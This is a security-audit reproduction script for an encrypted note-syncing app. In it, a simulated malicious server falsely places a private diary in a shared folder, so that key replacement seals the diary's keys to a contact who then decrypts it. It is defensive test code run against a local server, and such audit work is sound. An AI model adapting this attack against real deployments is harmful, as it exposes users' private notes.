// Audit 3, finding: H1's fix (0.9.33) is bypassed through the folder the server names.
// `KeyReplacement.recipient` takes a holder's role from the note's own record, or - when there is
// none - from the record of `whole.folder`, the folder the *server* says the note is in
// (`sealKeys`: `const folder = kind === 'doc' ? (whole.folder ?? null) : null`). A contact who is a
// member of any shared folder of the victim has a recorded role there; a server that answers
// `wholeLog` of a private note with `folder: <that folder>` and the contact as holder of every
// epoch gets the private note's new keys sealed to the contact, signed by the victim. `sameTies`
// does not stop it: the server leaves the note's ties alone, only `whole.folder` lies.
//
// As in audit 2's script, the "server" is a wrapper around `wholeLog`; the sealed keys are taken
// from the rewrite request and opened with the contact's private key, then the rewritten frames read.
//
//   cd packages/plugin && npx tsx --tsconfig scripts/tsconfig.json scripts/audit3/replace-keys-folder-fallback.mts
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { check, Device, eventually, finish, useServer } from '../harness.mjs'

const Y = await import('yjs')
const { docRoom, frameAad, CONTENT_FIELD } = await import('@mycel/shared')
const { aesKey, decrypt, epochKeyContext, fromBase64, splitSealed, unpackFrame, unseal } = await import('@mycel/shared/crypto')
const { loadConfig } = await import('../../../server/src/config.js')
const { startServer } = await import('../../../server/src/server.js')

const root = mkdtempSync(join(tmpdir(), 'audit3-replace-folder-'))
const server = await startServer(
  loadConfig({ HOST: '127.0.0.1', PORT: '0', MYCEL_DATA_DIR: root, MYCEL_REGISTRATION: 'open', MYCEL_JWT_SECRET: 'audit3-replace-folder-secret-of-32-chars' }),
  { logger: false, paceMs: 0, maxFailures: 1_000 }
)
useServer(`ws://127.0.0.1:${server.port}`)

const run = Date.now().toString(36)
const devices: Device[] = []
try {
  const victim = new Device(`vic${run}`, true, { 'Private/Diary.md': 'nobody else reads this\n', 'Team/Agenda.md': 'agenda\n' })
  const contact = new Device(`con${run}`, true, { 'Own.md': 'own\n' })
  devices.push(victim, contact)
  check((await victim.boot()) && (await contact.boot()), 'the victim and a contact start')
  const code = await (contact.contacts as NonNullable<typeof contact.contacts>).createCode()
  await victim.contacts?.redeem(code)
  check(await eventually(() => contact.contacts?.isContact(victim.accountId) === true && victim.contacts?.isContact(contact.accountId) === true, 15_000), 'they are contacts')
  check(await eventually(async () => (await victim.sync?.notYetSent(1_000)) === null), 'the notes are on the server')

  // The victim shares a folder - not the diary - with the contact, to read.
  await victim.folders?.share('Team', contact.accountId, 'read', false)
  const folderId = victim.index?.liveFolders().find(({ folder }) => folder.path === 'Team')?.folderId as string
  check(typeof folderId === 'string' && (await eventually(() => contact.vault.text('Shared/Team/Agenda.md') === 'agenda\n', 15_000)), 'the folder Team is shared with the contact')
  const docId = victim.index?.docIdForPath('Private/Diary.md') as string
  const room = docRoom(docId)
  check(victim.index?.entry(docId)?.folder === undefined && victim.index?.entry(docId)?.shared !== true, 'the diary is in no folder and shared with nobody')
  const contactKeys = contact.sync?.unlocked as unknown as { privateKey: CryptoKey; publicKey: Uint8Array }

  // The server says the diary is in the folder Team, and that the contact holds every key of it.
  type Whole = { epoch: number; keys: Record<string, number[]>; folder?: string }
  const api = victim.api as unknown as {
    wholeLog(room: string): Promise<Whole>
    rewrite(room: string, request: { keys: Record<string, Record<string, string>>; frames: Array<{ seq: number; data: string }> }): Promise<unknown>
  }
  const wholeLog = api.wholeLog.bind(api)
  api.wholeLog = async (asked) => {
    const whole = await wholeLog(asked)
    if (asked !== room) return whole
    return { ...whole, folder: folderId, keys: { ...whole.keys, [contact.accountId]: Array.from({ length: whole.epoch + 1 }, (_, epoch) => epoch) } }
  }
  let captured: { keys: Record<string, string>; frames: Array<{ seq: number; data: string }> } | null = null
  const rewrite = api.rewrite.bind(api)
  api.rewrite = async (asked, request) => {
    if (asked === room) {
      captured = { keys: request.keys[contact.accountId] ?? {}, frames: request.frames }
      const { [contact.accountId]: _taken, ...keys } = request.keys
      return rewrite(asked, { ...request, keys })
    }
    return rewrite(asked, request)
  }

  await victim.shutdown()
  const stopped = await victim.replaceKeys('an entirely new horse, battery and staple').then(
    () => null,
    (error: unknown) => (error instanceof Error ? error.message : String(error))
  )
  console.log('      the replacement:', stopped ?? 'went through')
  const sealed = captured ? Object.entries((captured as { keys: Record<string, string> }).keys) : []
  console.log(`      keys of the private diary sealed to the contact: ${sealed.length}`)
  let read = ''
  if (captured && sealed.length > 0) {
    const doc = new Y.Doc()
    for (const [epoch, value] of sealed) {
      const parts = splitSealed(value)
      if (!parts) continue
      const raw = await unseal(contactKeys.privateKey, contactKeys.publicKey, parts.sealed, epochKeyContext(room, Number(epoch)))
      const key = await aesKey(raw)
      for (const frame of (captured as { frames: Array<{ seq: number; data: string }> }).frames) {
        const opened = await decrypt(key, fromBase64(frame.data), frameAad(room, Number(epoch))).catch(() => null)
        const content = opened ? unpackFrame(opened) : null
        if (content) Y.applyUpdate(doc, content.update)
      }
    }
    read = doc.getText(CONTENT_FIELD).toString()
  }
  console.log('      what the contact reads of the private diary:', JSON.stringify(read))
  check(sealed.length === 0 && read === '', "EXPECTED SAFE: a private note's keys go to nobody the account did not give it to (FAILS = finding reproduced)")
} catch (error) {
  check(false, 'the reproduction ran to the end', error instanceof Error ? error.stack : String(error))
} finally {
  for (const device of devices) await device.shutdown().catch(() => undefined)
  await server.close()
  rmSync(root, { recursive: true, force: true })
}
finish()
